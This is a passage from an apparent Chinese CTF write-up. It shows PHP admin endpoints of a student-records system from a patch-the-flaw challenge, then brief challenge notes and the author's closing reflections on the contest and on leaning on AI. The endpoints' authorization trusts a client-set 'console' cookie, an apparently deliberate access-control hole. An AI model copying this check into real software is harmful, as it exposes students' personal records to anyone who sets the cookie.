        $this->assertConsole(self::CONSOLE_ADMIN);

        $student = $this->findStudentByUid((string)$this->request->get('uid', ''));
        return ['ok' => true, 'student' => $student->profile()];
    }

    /**
     * 学生头像（档案照片或占位图）。
     */
    public function actionGetAvatar4Admin()
    {
        $this->assertConsole(self::CONSOLE_ADMIN);

        $student = $this->findStudentByUid((string)$this->request->get('uid', ''));
        return $this->avatarOf($student);
    }

    /**
     * 系统更新日志。
     */
    public function actionGetUpdateLog4Admin()
    {
        $this->assertConsole(self::CONSOLE_ADMIN);

        $path = $this->getParam('dataPath') . '/update.log';
        $entries = [];
        $lines = is_file($path) ? file($path, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) : [];
        foreach (array_reverse($lines) as $line) {
            if (preg_match('/^(\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}) \[(\w+)\] (.+)$/u', $line, $matches) !== 1) {
                continue;
            }
            $entries[] = [
                'time' => $matches[1],
                'level' => $matches[2],
                'message' => $matches[3],
            ];
        }
        return ['ok' => true, 'entries' => $entries, 'total' => count($entries)];
    }

    /**
     * 数据统计。
     */
    public function actionGetStats4Admin()
    {
        $this->assertConsole(self::CONSOLE_ADMIN);

        $term = (string)$this->request->get('term', $this->getParam('currentTerm'));
        $active = 0;
        $byStatus = Student::countByStatus();
        foreach ($byStatus as $row) {
            if ((string)$row['status'] === '在读') {
                $active = (int)$row['total'];
            }
        }
        return [
            'ok' => true,
            'term' => $term,
            'total' => Student::count(),
            'active' => $active,
            'byStatus' => $byStatus,
            'byClass' => Student::countByClass(),
            'courses' => Course::countByTerm($term),
        ];
    }

    // ==================== 内部方法 ====================

    /**
     * 当前控制台上下文：页面登录后由前端记录所在控制台，接口按上下文决定返回口径。
     */
    protected function consoleContext()
    {
        $context = (string)$this->request->getCookie('console', '');
        return $context === '' ? self::CONSOLE_STUDENT : $context;
    }

    /**
     * 上下文校验：部分接口只在指定控制台开放。
     */
    protected function assertConsole($context)
    {
        if ($this->consoleContext() !== (string)$context) {
            throw new ForbiddenHttpException('当前界面不支持该操作');
        }
    }

    /**
     * 当前会话对应的学生档案。
     *
     * @return Student
     */
    protected function currentStudent()
    {
        $identity = $this->identity;
        if ($identity === null || $identity['role'] !== Role::STUDENT) {
            throw new ForbiddenHttpException('该接口仅供学生账号使用');
        }
        $student = Student::findOne(['id' => (int)$identity['id']]);
        if ($student === null) {
            throw new NotFoundHttpException('学生档案不存在');
        }
        return $student;
    }

    /**
     * 按 uid 取学生档案。
     *
     * @return Student
     */
    protected function findStudentByUid($uid)
    {
        if ($uid === '' || ctype_digit($uid) === false) {
            throw new BadRequestHttpException('uid 参数不合法');
        }
        $student = Student::findOne(['id' => (int)$uid]);
        if ($student === null) {
            throw new NotFoundHttpException('学生档案不存在');
        }
        return $student;
    }

    /**
     * 头像响应：已导入照片的学生读档案照片，其余按学号生成占位头像。
     *
     * @return BinaryResponse
     */
    protected function avatarOf(Student $student)
    {
        $photo = (string)$student->photo;
        if ($photo !== '') {
            $path = $this->getParam('dataPath') . '/avatars/' . basename($photo);
            if (is_file($path)) {
                return new BinaryResponse((string)file_get_contents($path), $this->mimeTypeOf($path));
            }
        }
        $stuNo = (string)$student->stu_no;
        return new BinaryResponse(AvatarRenderer::render($stuNo, $stuNo, (string)$student->photo_caption), 'image/png');
    }

    /**
     * 按扩展名判断内容类型。
     */
    protected function mimeTypeOf($path)
    {
        $extension = strtolower((string)pathinfo($path, PATHINFO_EXTENSION));
        $map = [
            'png' => 'image/png',
            'jpg' => 'image/jpeg',
            'jpeg' => 'image/jpeg',
            'gif' => 'image/gif',
        ];
        return isset($map[$extension]) ? $map[$extension] : 'application/octet-stream';
    }
}
```

#### 中转审计台-bigtoken_attachment

不知道怎么修复，我思考了下觉得这个题目应该是先攻击再修复，通过攻击读取到app.py，然后dump下来修复漏洞。

我没有拿到app.py，但是漏洞就是上面写的attack呢。

## 结语

这是我的最后一届省赛了，去年也是差不多的名次，拿的二等奖。。去年拿到二等奖的我还很开心，今年只剩下失望和不甘了。归结下来还是自己的原因。但是学弟们的表现超乎我的预期，很高兴看到他们拿到好名次，希望实验室和学弟学妹们越来越好。

说点其他的吧，我一直都觉得ai只是辅助，到现在也是，完全用ai辅助解出来的题根本是没有任何收获的。。。前段时间自己内心浮躁不安，某网杯通宵了过后更是无力。对CTF可以说是95%的失望了，剩下的只剩下情怀。

但是想对以后学ctf的ctfer说，你们还有时间，自己用心复现的收获完全不同，不要太依赖ai，它的东西真的不是你的。特别是当我复现完这次比赛。我真的实打实学到了东西不是吗。

结果重要，过程难道就不重要了吗？

